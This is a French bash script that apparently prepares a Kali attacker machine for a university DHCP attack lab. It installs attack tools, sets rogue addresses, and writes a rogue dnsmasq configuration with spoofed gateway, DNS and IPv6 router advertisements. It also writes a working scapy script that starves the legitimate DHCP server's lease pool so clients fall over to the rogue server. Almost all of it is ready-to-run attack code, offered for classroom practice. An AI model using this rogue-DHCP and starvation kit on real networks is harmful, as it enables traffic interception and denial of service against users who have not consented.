#!/usr/bin/env bash
# =============================================================================
# SAE 501 - Preparation de la machine attaquante (Kali) pour le lab DHCP
# Installe les outils, configure les adresses pirates, la conf dnsmasq et le
# script de starvation. Ne lance AUCUNE attaque : il te prepare le terrain.
#
# Usage :  sudo ./setup_attaque_dhcp.sh [interface]   (interface = eth0 par defaut)
# =============================================================================
set -uo pipefail

IFACE="${1:-eth0}"
V4_IP="172.16.0.254/24"
V6_IP="2001:db8:dead::1/64"
ROGUE_CONF="/etc/dnsmasq.d/rogue.conf"
STARVE="/root/starvation_dhcp.py"

if [[ $EUID -ne 0 ]]; then
  echo "[!] A lancer en root :  sudo $0 $IFACE"
  exit 1
fi

echo "[*] Interface cible : $IFACE"

# ----------------------------------------------------------------------------
# 1. Installation des outils
# ----------------------------------------------------------------------------
echo "[*] Installation des outils (yersinia, dhcpstarv, dnsmasq, scapy, tcpdump)..."
export DEBIAN_FRONTEND=noninteractive
if apt-get update -y >/dev/null 2>&1 && \
   apt-get install -y yersinia dhcpstarv dnsmasq python3-scapy tcpdump iproute2 >/dev/null 2>&1; then
  echo "[+] Outils installes."
else
  echo "[!] Echec de l'installation (probablement pas d'acces Internet dans le lab)."
  echo "    On continue : le script configure quand meme ce qui peut l'etre."
fi

# Empeche le service dnsmasq de demarrer tout seul (on le lancera a la main en -d)
systemctl stop dnsmasq    >/dev/null 2>&1 || true
systemctl disable dnsmasq >/dev/null 2>&1 || true

# ----------------------------------------------------------------------------
# 2. Adresses pirates sur l'interface
# ----------------------------------------------------------------------------
echo "[*] Configuration des adresses pirates sur $IFACE..."
ip addr add    "$V4_IP" dev "$IFACE" 2>/dev/null && echo "    [+] $V4_IP ajoutee"    || echo "    [=] $V4_IP deja presente"
ip -6 addr add "$V6_IP" dev "$IFACE" 2>/dev/null && echo "    [+] $V6_IP ajoutee" || echo "    [=] $V6_IP deja presente"
ip link set "$IFACE" up

# ----------------------------------------------------------------------------
# 3. Conf dnsmasq pirate
# ----------------------------------------------------------------------------
echo "[*] Ecriture de la conf dnsmasq pirate -> $ROGUE_CONF"
cat > "$ROGUE_CONF" <<EOF
interface=$IFACE
bind-interfaces
log-dhcp
dhcp-authoritative
# --- DHCPv4 pirate ---
dhcp-range=172.16.0.200,172.16.0.250,255.255.255.0,2m
dhcp-option=3,172.16.0.254
dhcp-option=6,172.16.0.254
# --- DNS menteur (preuve d'integrite) ---
address=/service-test.lan/172.16.0.254
# --- DHCPv6 pirate + annonces de routeur ---
enable-ra
dhcp-range=2001:db8:dead::100,2001:db8:dead::200,64,2m
dhcp-option=option6:dns-server,[2001:db8:dead::1]
EOF

# ----------------------------------------------------------------------------
# 4. Script de starvation (scapy) - cible UNIQUEMENT le serveur legitime
# ----------------------------------------------------------------------------
echo "[*] Ecriture du script de starvation -> $STARVE"
cat > "$STARVE" <<'PYEOF'
#!/usr/bin/env python3
# SAE 501 - DHCP starvation du serveur legitime (lab isole CML)
# Epuise le pool DHCPv4 legitime (192.168.0.150-155) en reservant les baux
# avec des MAC aleatoires, pour forcer les clients vers le serveur pirate.
from scapy.all import (Ether, IP, UDP, BOOTP, DHCP, srp1, sendp, mac2str, conf)
import random, time

IFACE = "eth0"
LEGIT_PREFIX = "192.168.0."
TRIES = 40

conf.checkIPaddr = False

def rand_mac():
    return "02:00:00:%02x:%02x:%02x" % (
        random.randint(0, 255), random.randint(0, 255), random.randint(0, 255))

locked = 0
for _ in range(TRIES):
    mac = rand_mac()
    xid = random.randint(1, 0xFFFFFFFF)
    discover = (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
                IP(src="0.0.0.0", dst="255.255.255.255") /
                UDP(sport=68, dport=67) /
                BOOTP(chaddr=mac2str(mac), xid=xid, flags=0x8000) /
                DHCP(options=[("message-type", "discover"), "end"]))
    ans = srp1(discover, iface=IFACE, timeout=2, verbose=0)
    if not ans or not ans.haslayer(BOOTP):
        continue
    offered = ans[BOOTP].yiaddr
    server_id = None
    for opt in ans[DHCP].options:
        if isinstance(opt, tuple) and opt[0] == "server_id":
            server_id = opt[1]
    if not offered.startswith(LEGIT_PREFIX) or server_id is None:
        continue
    request = (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
               IP(src="0.0.0.0", dst="255.255.255.255") /
               UDP(sport=68, dport=67) /
               BOOTP(chaddr=mac2str(mac), xid=xid, flags=0x8000) /
               DHCP(options=[("message-type", "request"),
                             ("server_id", server_id),
                             ("requested_addr", offered), "end"]))
    sendp(request, iface=IFACE, verbose=0)
    locked += 1
    print("[+] bail legitime verrouille : %s (MAC %s)" % (offered, mac))
    time.sleep(0.2)

print("\n[=] %d adresses legitimes reservees. Verifie : show ip dhcp pool" % locked)
PYEOF
chmod +x "$STARVE"

# Adapte l'interface du script scapy si differente de eth0
if [[ "$IFACE" != "eth0" ]]; then
  sed -i "s/^IFACE = \"eth0\"/IFACE = \"$IFACE\"/" "$STARVE"
fi

# ----------------------------------------------------------------------------
# 5. Recap
# ----------------------------------------------------------------------------
echo
echo "=========================== PRET A ATTAQUER ==========================="
echo
echo " Verifie d'abord les adresses :   ip a show $IFACE"
echo
echo " 1) Serveur DHCP pirate (v4 + v6) :"
echo "      sudo dnsmasq -C $ROGUE_CONF -d"
echo
echo " 2) DHCP starvation du serveur legitime (au choix) :"
echo "      sudo python3 $STARVE          # scapy, cible le legitime (propre)"
echo "      sudo dhcpstarv -i $IFACE      # aveugle : Ctrl+C quand pool vide"
echo "      sudo yersinia -G              # interface graphique, onglet DHCP"
echo
echo " 3) Preuve d'interception (pendant que le client genere du trafic) :"
echo "      sudo tcpdump -i $IFACE -n"
echo
echo " Rappel cote client (Kali) pour declencher la bascule :"
echo "      sudo dhclient -r eth0 ; sudo dhclient -v eth0"
echo "      sudo dhclient -6 -r eth0 ; sudo dhclient -6 -v eth0"
echo "======================================================================="